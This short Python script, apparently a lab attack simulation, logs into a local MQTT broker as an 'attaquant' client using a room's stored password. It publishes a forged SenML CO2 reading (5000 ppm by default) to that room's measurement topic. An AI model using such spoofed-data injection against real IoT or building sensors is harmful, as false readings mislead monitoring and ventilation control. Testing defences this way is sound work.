import sys
import time
import paho.mqtt.client as mqtt
import kpn_senml as senml

PIECE = sys.argv[1] if len(sys.argv) > 1 else "salle1"
VALEUR = float(sys.argv[2]) if len(sys.argv) > 2 else 5000
client = mqtt.Client(client_id="attaquant-" + PIECE)
client.username_pw_set(PIECE, __import__("json").load(open("mots_de_passe.json"))[PIECE])
client.tls_set(ca_certs="certs/ca.crt")
client.connect("localhost", 8883, keepalive=60)
client.loop_start()
pack = senml.SenmlPack(PIECE)
pack.base_time = time.time()
pack.add(senml.SenmlRecord("co2", unit="ppm", value=VALEUR))
info = client.publish("air/" + PIECE + "/mesures", pack.to_cbor(), qos=1)
info.wait_for_publish()
print("Valeur injectee :", VALEUR)
client.disconnect()
